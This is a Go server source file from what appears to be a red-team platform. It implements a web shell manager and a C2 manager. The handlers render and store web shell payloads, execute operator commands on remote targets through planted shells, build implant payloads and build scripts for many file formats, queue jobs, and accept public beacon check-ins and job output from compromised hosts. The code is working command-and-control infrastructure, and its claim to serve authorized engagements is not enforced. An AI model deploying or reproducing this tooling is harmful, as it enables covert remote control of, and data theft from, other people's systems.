package server

// Web Shell Manager and C2 Manager (function panels). Two resources:
//
//   - Web shells: the operator (or a task agent) registers a shell after
//     placing it on an authorized target. The exact payload source is kept in
//     the database, downloadable from the panel, and every command the operator
//     runs through the panel is recorded with its output.
//   - Implants: the panel builds one implant record per target (payload kind,
//     OS/arch, callback URL, beacon key, sleep). Text payloads (ps1, vbs, js,
//     sh, raw) are generated server-side and downloadable as-is; native
//     payloads (elf/pe/dll/macho/deb/msi/jar/apk) get the exact build script
//     (build.sh on Linux, build.ps1 on Windows) that wraps the Go implant in
//     cmd/implant. Beacons check in on the public endpoints at the bottom.
//
// Everything here is engagement tooling for authorized targets, exactly like
// the rest of the platform: the operator confirms authorization when starting
// the task, and the beacon endpoints only respond to implant ids the panel
// itself created.

import (
	"crypto/hmac"
	"crypto/sha256"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"errors"
	"io"
	"net/http"
	"net/url"
	"strconv"
	"strings"
	"time"

	"github.com/Autumn-27/artex/db"
	"github.com/Autumn-27/artex/shellpayload"
)

const (
	// shellExecTimeout bounds one web shell command run from the panel.
	shellExecTimeout = 30 * time.Second
	// shellMaxOutputBytes caps what one exec stores/returns.
	shellMaxOutputBytes = 1 << 20
)

func writeShellErr(w http.ResponseWriter, err error) {
	switch {
	case errors.Is(err, db.ErrShellInvalid), errors.Is(err, db.ErrImplantInvalid):
		writeErr(w, http.StatusBadRequest, err.Error())
	case errors.Is(err, db.ErrShellNotFound), errors.Is(err, db.ErrImplantNotFound), errors.Is(err, db.ErrJobNotFound):
		writeErr(w, http.StatusNotFound, err.Error())
	default:
		writeErr(w, http.StatusInternalServerError, err.Error())
	}
}

// GET /api/webshells: the shells plus the generatable payload catalog.
func (s *Server) getWebshells(w http.ResponseWriter, r *http.Request) {
	pg := s.pg(w)
	if pg == nil {
		return
	}
	var shells []*db.WebShell
	var err error
	if tid := strings.TrimSpace(r.URL.Query().Get("task_id")); tid != "" {
		id, perr := strconv.ParseInt(tid, 10, 64)
		if perr != nil {
			writeErr(w, 400, "invalid task id")
			return
		}
		shells, err = pg.ListWebShellsByTask(id)
	} else {
		shells, err = pg.ListWebShells()
	}
	if err != nil {
		writeShellErr(w, err)
		return
	}
	writeJSON(w, 200, map[string]any{
		"shells": shells,
		"types":  shellpayload.WebshellTypes(),
	})
}

// POST /api/webshells: generate (or register a custom) web shell. With kind
// set and payload empty the server renders the template; with payload set the
// exact source is kept as given.
func (s *Server) postWebshells(w http.ResponseWriter, r *http.Request) {
	pg := s.pg(w)
	if pg == nil {
		return
	}
	var body struct {
		TaskID      *int64 `json:"task_id"`
		Name        string `json:"name"`
		Kind        string `json:"kind"`
		Key         string `json:"key"`
		Filename    string `json:"filename"`
		Localization string `json:"localization"`
		URL         string `json:"url"`
		Payload     string `json:"payload"`
		Status      string `json:"status"`
	}
	if err := decode(w, r, &body); err != nil {
		return
	}
	kind := strings.ToLower(strings.TrimSpace(body.Kind))
	if body.Payload == "" {
		src, err := shellpayload.RenderWebshell(kind, body.Key)
		if err != nil {
			writeErr(w, 400, err.Error())
			return
		}
		body.Payload = src
		if body.Key == "" {
			body.Key = shellpayload.DefaultKey
		}
	} else if kind == "" {
		kind = "custom"
	}
	if body.Filename == "" {
		ext := shellpayload.WebshellExt(kind)
		if ext == "" {
			ext = ".txt"
		}
		body.Filename = "shell_" + strconv.FormatInt(time.Now().Unix(), 36) + ext
	}
	shell, err := pg.CreateWebShell(db.ShellInput{
		TaskID:       body.TaskID,
		Name:         body.Name,
		Kind:         kind,
		Filename:     body.Filename,
		Localization: body.Localization,
		ShellKey:     body.Key,
		URL:          body.URL,
		Payload:      body.Payload,
		Owner:        "operator",
		Status:       body.Status,
	})
	if err != nil {
		writeShellErr(w, err)
		return
	}
	writeJSON(w, 200, shell)
}

// GET /api/webshells/{id}: one shell with its recent commands.
func (s *Server) getWebshell(w http.ResponseWriter, r *http.Request) {
	pg := s.pg(w)
	if pg == nil {
		return
	}
	id, ok := pathInt(r, "id")
	if !ok {
		writeErr(w, 400, "invalid shell id")
		return
	}
	shell, err := pg.GetWebShell(id)
	if err != nil {
		writeShellErr(w, err)
		return
	}
	if shell == nil {
		writeErr(w, 404, "web shell not found")
		return
	}
	cmds, err := pg.ListShellCommands(id, 100)
	if err != nil {
		writeShellErr(w, err)
		return
	}
	writeJSON(w, 200, map[string]any{"shell": shell, "commands": cmds})
}

// PATCH /api/webshells/{id}: name / localization / url / status.
func (s *Server) patchWebshell(w http.ResponseWriter, r *http.Request) {
	pg := s.pg(w)
	if pg == nil {
		return
	}
	id, ok := pathInt(r, "id")
	if !ok {
		writeErr(w, 400, "invalid shell id")
		return
	}
	var body struct {
		Name         *string `json:"name"`
		Localization *string `json:"localization"`
		URL          *string `json:"url"`
		Status       *string `json:"status"`
	}
	if err := decode(w, r, &body); err != nil {
		return
	}
	shell, err := pg.UpdateWebShell(id, body.Name, body.Localization, body.URL, body.Status)
	if err != nil {
		writeShellErr(w, err)
		return
	}
	writeJSON(w, 200, shell)
}

// DELETE /api/webshells/{id}
func (s *Server) deleteWebshell(w http.ResponseWriter, r *http.Request) {
	pg := s.pg(w)
	if pg == nil {
		return
	}
	id, ok := pathInt(r, "id")
	if !ok {
		writeErr(w, 400, "invalid shell id")
		return
	}
	deleted, err := pg.DeleteWebShell(id)
	if err != nil {
		writeShellErr(w, err)
		return
	}
	if !deleted {
		writeErr(w, 404, "web shell not found")
		return
	}
	writeJSON(w, 200, map[string]any{"deleted": true})
}

// GET /api/webshells/{id}/payload: the exact shell source, as a file.
func (s *Server) getWebshellPayload(w http.ResponseWriter, r *http.Request) {
	pg := s.pg(w)
	if pg == nil {
		return
	}
	id, ok := pathInt(r, "id")
	if !ok {
		writeErr(w, 400, "invalid shell id")
		return
	}
	shell, err := pg.GetWebShell(id)
	if err != nil {
		writeShellErr(w, err)
		return
	}
	if shell == nil {
		writeErr(w, 404, "web shell not found")
		return
	}
	w.Header().Set("Content-Type", "application/octet-stream")
	w.Header().Set("Content-Disposition", `attachment; filename="`+shell.Filename+`"`)
	_, _ = w.Write([]byte(shell.Payload))
}

// POST /api/webshells/{id}/exec: run one command through the shell's URL and
// record input + output. Only for shells with a recorded URL.
func (s *Server) execWebshell(w http.ResponseWriter, r *http.Request) {
	pg := s.pg(w)
	if pg == nil {
		return
	}
	id, ok := pathInt(r, "id")
	if !ok {
		writeErr(w, 400, "invalid shell id")
		return
	}
	var body struct {
		Command string `json:"command"`
	}
	if err := decode(w, r, &body); err != nil {
		return
	}
	if strings.TrimSpace(body.Command) == "" {
		writeErr(w, 400, "command is required")
		return
	}
	shell, err := pg.GetWebShell(id)
	if err != nil {
		writeShellErr(w, err)
		return
	}
	if shell == nil {
		writeErr(w, 404, "web shell not found")
		return
	}
	if shell.URL == "" {
		writeErr(w, 400, "this shell has no URL recorded; set the addressable URL first")
		return
	}
	started := time.Now()
	status, out, execErr := runShellCommand(shell.URL, shell.ShellKey, body.Command)
	elapsed := time.Since(started).Milliseconds()
	errMsg := ""
	if execErr != nil {
		errMsg = execErr.Error()
	}
	cmd, err := pg.AddShellCommand(id, body.Command, out, status, elapsed, errMsg)
	if err != nil {
		writeShellErr(w, err)
		return
	}
	writeJSON(w, 200, cmd)
}

// runShellCommand posts ?k=<key>&a=cmd&cmd=<command> to the shell URL and
// returns the HTTP status with the body.
func runShellCommand(shellURL, key, command string) (int, string, error) {
	u, err := url.Parse(shellURL)
	if err != nil {
		return 0, "", err
	}
	q := u.Query()
	q.Set("k", key)
	q.Set("a", "cmd")
	q.Set("cmd", command)
	u.RawQuery = q.Encode()
	cl := &http.Client{Timeout: shellExecTimeout}
	resp, err := cl.Post(u.String(), "application/x-www-form-urlencoded", strings.NewReader(""))
	if err != nil {
		return 0, "", err
	}
	defer resp.Body.Close()
	raw, _ := io.ReadAll(io.LimitReader(resp.Body, shellMaxOutputBytes))
	if len(raw) >= shellMaxOutputBytes {
		raw = append(raw, []byte("\n…output truncated")...)
	}
	return resp.StatusCode, string(raw), nil
}

// ---------------------------------------------------------------------------
// C2 manager
// ---------------------------------------------------------------------------

// GET /api/c2/catalog: buildable implant kinds with their persistence notes.
func (s *Server) getC2Catalog(w http.ResponseWriter, _ *http.Request) {
	arts := shellpayload.ImplantArtifacts()
	out := make([]map[string]any, 0, len(arts))
	for _, a := range arts {
		out = append(out, map[string]any{
			"kind":     a.Kind,
			"os":       string(a.OS),
			"ext":      a.Ext,
			"filename": strings.ReplaceAll(a.Filename, "{id}", "…"),
			"comment":  a.Comment,
		})
	}
	writeJSON(w, 200, map[string]any{"artifacts": out})
}

// GET /api/c2/implants
func (s *Server) getC2Implants(w http.ResponseWriter, r *http.Request) {
	pg := s.pg(w)
	if pg == nil {
		return
	}
	var list []*db.C2Implant
	var err error
	if tid := strings.TrimSpace(r.URL.Query().Get("task_id")); tid != "" {
		id, perr := strconv.ParseInt(tid, 10, 64)
		if perr != nil {
			writeErr(w, 400, "invalid task id")
			return
		}
		list, err = pg.ListC2ImplantsByTask(id)
	} else {
		list, err = pg.ListC2Implants()
	}
	if err != nil {
		writeShellErr(w, err)
		return
	}
	events, err := pg.ListC2Events(nil, 50)
	if err != nil {
		writeShellErr(w, err)
		return
	}
	writeJSON(w, 200, map[string]any{"implants": list, "events": events})
}

// POST /api/c2/implants: create one implant build.
func (s *Server) postC2Implants(w http.ResponseWriter, r *http.Request) {
	pg := s.pg(w)
	if pg == nil {
		return
	}
	var body struct {
		TaskID      *int64 `json:"task_id"`
		Name        string `json:"name"`
		Kind        string `json:"kind"`
		OS          string `json:"os"`
		Arch        string `json:"arch"`
		CallbackURL string `json:"callback_url"`
		FallbackURL string `json:"fallback_url"`
		Key         string `json:"key"`
		Sleep       int    `json:"sleep_seconds"`
	}
	if err := decode(w, r, &body); err != nil {
		return
	}
	spec, err := shellpayload.NormalizeSpec(shellpayload.ImplantSpec{
		Kind: body.Kind, OS: shellpayload.ImplantOS(body.OS), Arch: body.Arch,
		Callback: body.CallbackURL, Fallback: body.FallbackURL, Key: body.Key, Sleep: body.Sleep,
	})
	if err != nil {
		writeErr(w, 400, err.Error())
		return
	}
	impl, err := pg.CreateC2Implant(db.ImplantInput{
		TaskID:      body.TaskID,
		Name:        body.Name,
		Kind:        spec.Kind,
		OS:          string(spec.OS),
		Arch:        spec.Arch,
		CallbackURL: spec.Callback,
		FallbackURL: spec.Fallback,
		ImplantID:   spec.ID,
		ImplantKey:  spec.Key,
		SleepSecond: spec.Sleep,
		Filename:    shellpayload.ImplantFilename(spec),
		Owner:       "operator",
	})
	if err != nil {
		writeShellErr(w, err)
		return
	}
	if err := s.storeImplantArtifact(pg, impl, spec); err != nil {
		writeShellErr(w, err)
		return
	}
	_ = pg.AddC2Event(&impl.ID, "build", "implant built", "kind="+spec.Kind+" os="+string(spec.OS)+" arch="+spec.Arch)
	impl, _ = pg.GetC2Implant(impl.ID)
	writeJSON(w, 200, impl)
}

// storeImplantArtifact renders the artifact for text kinds and records the
// build (script) for native kinds. The artifact bytes stay in the DB build_log
// for text payloads and the build scripts; no file needs to survive restarts.
func (s *Server) storeImplantArtifact(pg *db.DB, impl *db.C2Implant, spec shellpayload.ImplantSpec) error {
	build, err := shellpayload.RenderImplant(spec)
	if err != nil {
		return err
	}
	log := ""
	status := db.ImplantBuildOK
	switch {
	case build.Source != "":
		log = build.Source
	case build.LinuxScript != "":
		log = build.LinuxScript
	case build.WindowsScript != "":
		log = build.WindowsScript
	default:
		status = db.ImplantBuildError
		log = "no artifact renderer for kind " + spec.Kind
	}
	return pg.UpdateC2ImplantBuild(impl.ID, build.Filename, "", int64(len(log)),
		sha256Hex(log), build.Command, log, status)
}

// GET /api/c2/implants/{id}: one implant with jobs + events.
func (s *Server) getC2Implant(w http.ResponseWriter, r *http.Request) {
	pg := s.pg(w)
	if pg == nil {
		return
	}
	id, ok := pathInt(r, "id")
	if !ok {
		writeErr(w, 400, "invalid implant id")
		return
	}
	impl, err := pg.GetC2Implant(id)
	if err != nil {
		writeShellErr(w, err)
		return
	}
	if impl == nil {
		writeErr(w, 404, "implant not found")
		return
	}
	jobs, err := pg.ListC2Jobs(id, 100)
	if err != nil {
		writeShellErr(w, err)
		return
	}
	events, err := pg.ListC2Events(&id, 100)
	if err != nil {
		writeShellErr(w, err)
		return
	}
	writeJSON(w, 200, map[string]any{"implant": impl, "jobs": jobs, "events": events})
}

// DELETE /api/c2/implants/{id}
func (s *Server) deleteC2Implant(w http.ResponseWriter, r *http.Request) {
	pg := s.pg(w)
	if pg == nil {
		return
	}
	id, ok := pathInt(r, "id")
	if !ok {
		writeErr(w, 400, "invalid implant id")
		return
	}
	deleted, err := pg.DeleteC2Implant(id)
	if err != nil {
		writeShellErr(w, err)
		return
	}
	if !deleted {
		writeErr(w, 404, "implant not found")
		return
	}
	writeJSON(w, 200, map[string]any{"deleted": true})
}

// GET /api/c2/implants/{id}/artifact: the payload file (text kinds) or the
// exact build script (native kinds), as a download.
func (s *Server) getC2ImplantArtifact(w http.ResponseWriter, r *http.Request) {
	pg := s.pg(w)
	if pg == nil {
		return
	}
	id, ok := pathInt(r, "id")
	if !ok {
		writeErr(w, 400, "invalid implant id")
		return
	}
	impl, err := pg.GetC2Implant(id)
	if err != nil {
		writeShellErr(w, err)
		return
	}
	if impl == nil {
		writeErr(w, 404, "implant not found")
		return
	}
	w.Header().Set("Content-Type", "application/octet-stream")
	w.Header().Set("Content-Disposition", `attachment; filename="`+impl.Filename+`"`)
	_, _ = w.Write([]byte(impl.BuildLog))
}

// POST /api/c2/implants/{id}/jobs: queue a command for the implant's next
// checkin.
func (s *Server) postC2Job(w http.ResponseWriter, r *http.Request) {
	pg := s.pg(w)
	if pg == nil {
		return
	}
	id, ok := pathInt(r, "id")
	if !ok {
		writeErr(w, 400, "invalid implant id")
		return
	}
	var body struct {
		Command string `json:"command"`
	}
	if err := decode(w, r, &body); err != nil {
		return
	}
	impl, err := pg.GetC2Implant(id)
	if err != nil {
		writeShellErr(w, err)
		return
	}
	if impl == nil {
		writeErr(w, 404, "implant not found")
		return
	}
	job, err := pg.EnqueueC2Job(id, body.Command)
	if err != nil {
		writeShellErr(w, err)
		return
	}
	_ = pg.AddC2Event(&id, "note", "job queued: "+job.Command, "")
	writeJSON(w, 200, job)
}

// ---------------------------------------------------------------------------
// Beacon endpoints (public: the implant has only its id + key)
// ---------------------------------------------------------------------------

// GET /api/c2/checkin: a beacon polls in and takes the next queued job.
// ctx is "host|user|os|arch|id" (order free-form; only recorded). A past
// expiry queues a die job once and marks the implant dead.
func (s *Server) c2Checkin(w http.ResponseWriter, r *http.Request) {
	pg := s.m.pg
	if pg == nil {
		writeErr(w, 503, "management console data source (PostgreSQL) is not connected")
		return
	}
	beaconID := strings.TrimSpace(r.URL.Query().Get("id"))
	key := r.URL.Query().Get("key")
	ctx := r.URL.Query().Get("ctx")
	impl, err := pg.GetC2ImplantByBeaconID(beaconID)
	if err != nil {
		writeShellErr(w, err)
		return
	}
	if impl == nil {
		writeJSON(w, 200, map[string]any{"ok": false, "error": "unknown implant"})
		return
	}
	if impl.ImplantKey != "" && key != impl.ImplantKey {
		writeJSON(w, 200, map[string]any{"ok": false, "error": "bad key"})
		return
	}
	host, userName, osName, arch := parseCheckinCtx(ctx)
	if _, err := pg.TouchC2ImplantCheckin(beaconID, host, userName, osName, arch, ctx, clientIP(r, s.trustedProxies), 0); err != nil {
		writeShellErr(w, err)
		return
	}
	_ = pg.AddC2Event(&impl.ID, "checkin", "checkin from "+host, "")
	// Expired implant: queue one die job and mark it dead.
	if impl.ExpiresAt != nil && time.Now().After(*impl.ExpiresAt) && impl.Status != db.ImplantStatusDead {
		if _, err := pg.EnqueueC2JobKind(impl.ID, db.JobDie, "", "", ""); err == nil {
			_ = pg.SetC2ImplantStatus(impl.ID, db.ImplantStatusDead)
			_ = pg.AddC2Event(&impl.ID, "note", "implant expired; die queued", "")
		}
	}
	job, err := pg.NextC2JobKind(impl.ID)
	if err != nil {
		writeShellErr(w, err)
		return
	}
	resp := map[string]any{"ok": true, "id": impl.ID, "sleep": impl.SleepSeconds, "jitter": impl.JitterSeconds}
	if job != nil {
		resp["job"] = map[string]any{
			"id": job.ID, "kind": job.Kind, "cmd": job.Cmd, "path": job.Path, "data": job.Data,
		}
	}
	writeJSON(w, 200, resp)
}

// POST /api/c2/result: a beacon posts a finished job's output. The body's
// HMAC (X-Art-Sign, keyed by the implant key) is verified when present.
func (s *Server) c2Result(w http.ResponseWriter, r *http.Request) {
	pg := s.m.pg
	if pg == nil {
		writeErr(w, 503, "management console data source (PostgreSQL) is not connected")
		return
	}
	r.Body = http.MaxBytesReader(w, r.Body, 16<<20)
	raw, err := io.ReadAll(r.Body)
	if err != nil {
		writeErr(w, 400, "invalid body")
		return
	}
	var body struct {
		ID  string `json:"id"`
		Job int64  `json:"job"`
		Out string `json:"out"`
		Err string `json:"err"`
	}
	if err := json.Unmarshal(raw, &body); err != nil {
		writeErr(w, 400, "invalid JSON: "+err.Error())
		return
	}
	impl, err := pg.GetC2ImplantByBeaconID(strings.TrimSpace(body.ID))
	if err != nil {
		writeShellErr(w, err)
		return
	}
	if impl == nil {
		writeJSON(w, 200, map[string]any{"ok": false, "error": "unknown implant"})
		return
	}
	if sig := strings.TrimSpace(r.Header.Get("X-Art-Sign")); sig != "" && impl.ImplantKey != "" {
		m := hmac.New(sha256.New, []byte(impl.ImplantKey))
		m.Write(raw)
		if !hmac.Equal([]byte(sig), []byte(hex.EncodeToString(m.Sum(nil)))) {
			writeJSON(w, 200, map[string]any{"ok": false, "error": "bad signature"})
			return
		}
	}
	jobs, err := pg.ListC2Jobs(impl.ID, 500)
	if err != nil {
		writeShellErr(w, err)
		return
	}
	var job *db.C2Job
	for _, j := range jobs {
		if j.ID == body.Job {
			job = j
			break
		}
	}
	if job == nil {
		writeJSON(w, 200, map[string]any{"ok": false, "error": "unknown job"})
		return
	}
	out := body.Out
	if dec, err := base64.StdEncoding.DecodeString(body.Out); err == nil {
		out = string(dec)
	}
	if err := pg.FinishC2JobOutput(job.ID, impl.ID, job.Kind, job.Path, out, body.Err); err != nil {
		writeShellErr(w, err)
		return
	}
	summary := "job done"
	if body.Err != "" {
		summary = "job error: " + body.Err
	}
	_ = pg.AddC2Event(&impl.ID, "result", summary, out)
	writeJSON(w, 200, map[string]any{"ok": true})
}

// parseCheckinCtx splits "host|user|os|arch|id" into its first four parts.
func parseCheckinCtx(ctx string) (host, user, osName, arch string) {
	parts := strings.Split(ctx, "|")
	get := func(i int) string {
		if i < len(parts) {
			return strings.TrimSpace(parts[i])
		}
		return ""
	}
	return get(0), get(1), get(2), get(3)
}

func sha256Hex(s string) string {
	sum := sha256.Sum256([]byte(s))
	return hex.EncodeToString(sum[:])
}
